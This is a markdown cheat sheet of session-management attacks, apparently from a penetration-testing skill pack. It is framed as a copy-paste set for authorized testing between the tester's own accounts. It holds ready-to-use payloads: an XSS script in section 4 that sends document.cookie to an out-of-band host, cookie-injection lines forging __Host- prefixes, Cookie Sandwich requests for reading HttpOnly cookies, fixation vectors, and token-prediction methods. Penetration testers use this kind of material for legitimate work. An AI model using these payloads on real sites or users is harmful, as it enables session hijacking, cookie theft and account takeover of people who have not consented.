# Session-Attack Arsenal — `godmode-session-attacks`

Copy-paste set for authorized session-management testing. `SKILL.md` carries the curated subset and methodology. Demonstrate between two test accounts you control — never ride a real user's session.

---

## 1. Session mechanism recon

```text
# Inventory every Set-Cookie and its flags:
Set-Cookie: SESSION=...; Path=/; Domain=.target.com; HttpOnly; Secure; SameSite=Lax; Max-Age=...
# Classify: opaque server-side ID vs JWT (-> godmode-jwt). Find secondary tokens:
remember_me / rememberme / persistent   csrf / xsrf   refresh   auth   device / trust
# Where does the token travel? cookie | Authorization header | URL query (!) | body | WebSocket frame
# Harvest 500-5000 IDs for entropy (log in/out loop or hit the token-issuing endpoint).
```

## 2. Fixation delivery vectors

```text
# Precondition: server accepts an attacker-chosen ID AND keeps it across login.
# Deliver the fixed ID to the victim:
- URL/param (if app reads session from URL):  https://app/?sessionid=KNOWN  ; ?PHPSESSID=KNOWN
- Subdomain cookie injection: from sibling/XSS'd subdomain set  Set-Cookie: SESSION=KNOWN; Domain=.target.com
- CRLF / response splitting that injects a Set-Cookie header
- (historical) <meta http-equiv="Set-Cookie">: ignored by current browsers (Firefox 68+, MDN); do not report
- Cookie tossing: overwrite the parent-domain cookie from a weak subdomain (see bypasses.md)
# Then: victim logs in with KNOWN -> attacker reuses KNOWN -> authenticated as victim.
```

## 3. Entropy / prediction

```text
# Structural weaknesses to decode and manipulate:
base64("user:1001:1706...")        -> decode, change id, re-encode
MD5(username) / MD5(userid+ts)     -> compute neighbors
sequential / timestamp-seeded      -> predict adjacent IDs
short length (<64 bits)            -> brute adjacent/likely IDs against an authed endpoint
# Burp Sequencer: Live capture 1000s of tokens -> FIPS/entropy estimate. Keep one token type per run.
```

## 4. Cookie-flag abuse

```text
# Missing HttpOnly -> document.cookie theft via XSS (pair with godmode-xss):
<script>fetch('https://oast/?c='+encodeURIComponent(document.cookie))</script>
# Missing Secure   -> cookie sent over cleartext HTTP (MITM / no-HSTS) -> capture on wire.
# SameSite=None/absent + no CSRF token -> cross-site requests ride the session (-> CSRF).
# Domain=.target.com (overly broad) -> a vulnerable subdomain reads/sets the main cookie.
```

## 5. Cookie Sandwich (steal HttpOnly cookies — PortSwigger 2025)

```text
# Legacy RFC2109 parsing (e.g. Tomcat with $Version) lets a quoted cookie "swallow" cookies
# between two attacker-set cookies, so a reflecting endpoint echoes the HttpOnly value.
GET / HTTP/1.1
Cookie: param1="start; sessionId=<HttpOnly secret gets captured here>; param2=end"
# Needs: an app that reflects the crafted cookie value, and a read channel (CORS-with-credentials or same-origin XSS).
# Enabling trick: set a $Version=1 cookie to switch the server into legacy parse mode; control cookie ORDER.
```

## 6. Cookie Chaos — `__Host-`/`__Secure-` prefix bypass (PortSwigger, 2025)

```text
# Unicode-whitespace prefix forgery (from a subdomain; server must trim the name):
document.cookie=`${String.fromCodePoint(0x2000)}__Host-sess=INJECTED; Domain=.target.com; Path=/`;
# Raw-header probe in Repeater (HTTP/1.1): prepend bytes E2 80 80 to the cookie name, or use
#   PortSwigger's CookiePrefixBypass.bambda custom action.
# Legacy-splitting variant on Java servers (confirm per target):
document.cookie=`$Version=1,__Host-sess=INJECTED; Domain=.target.com; Path=/x`;
# Firefox < 105: special characters in the name bypassed the secure-context check (CVE-2022-40958).
# Full notes and proof rules: bypasses.md section 2.
```

## 7. Session puzzling (variable overloading)

```text
# The app writes the same session key at different stages with different trust.
# e.g. password-reset flow does session["user"]=<target> WITHOUT auth; a later page trusts session["user"].
# Walk a PARTIAL flow to populate the key, then hit the page that reads it as "logged in".
# Map which flows write which session keys (reset, registration, "preview", impersonation, cart).
```

## 8. Broken logout / no invalidation

```text
# After logout, replay a captured authenticated request with the OLD cookie/token:
- still 200 with data -> logout cleared only the client cookie, not server state.
# JWT sessions: "logout" without a denylist -> stolen token valid until exp (-> godmode-jwt).
# Refresh tokens not revoked on logout -> re-mint access tokens -> persistence.
# Cookie valid after password change? after long idle? after account disable?
```

## 9. Rotation / concurrency / remember-me

```text
# No rotation on privilege change: ID unchanged after login or step-up -> widened fixation window,
#   old IDs retain new privileges.
# Concurrent sessions: log in from two contexts; both valid with no limit/notice -> hijack invisible.
# Remember-me tokens: long-lived; sometimes derived from predictable data (base64(user:hash));
#   not revoked on password change/logout; accepted cross-account.
```

## 10. Token-in-URL leakage

```text
# Any endpoint putting the session/token in the query string leaks via Referer, history, proxy logs,
# shared links. Grep traffic for ?token= ?sid= ?sessionid= ?auth= ?jwt= in URLs.
```
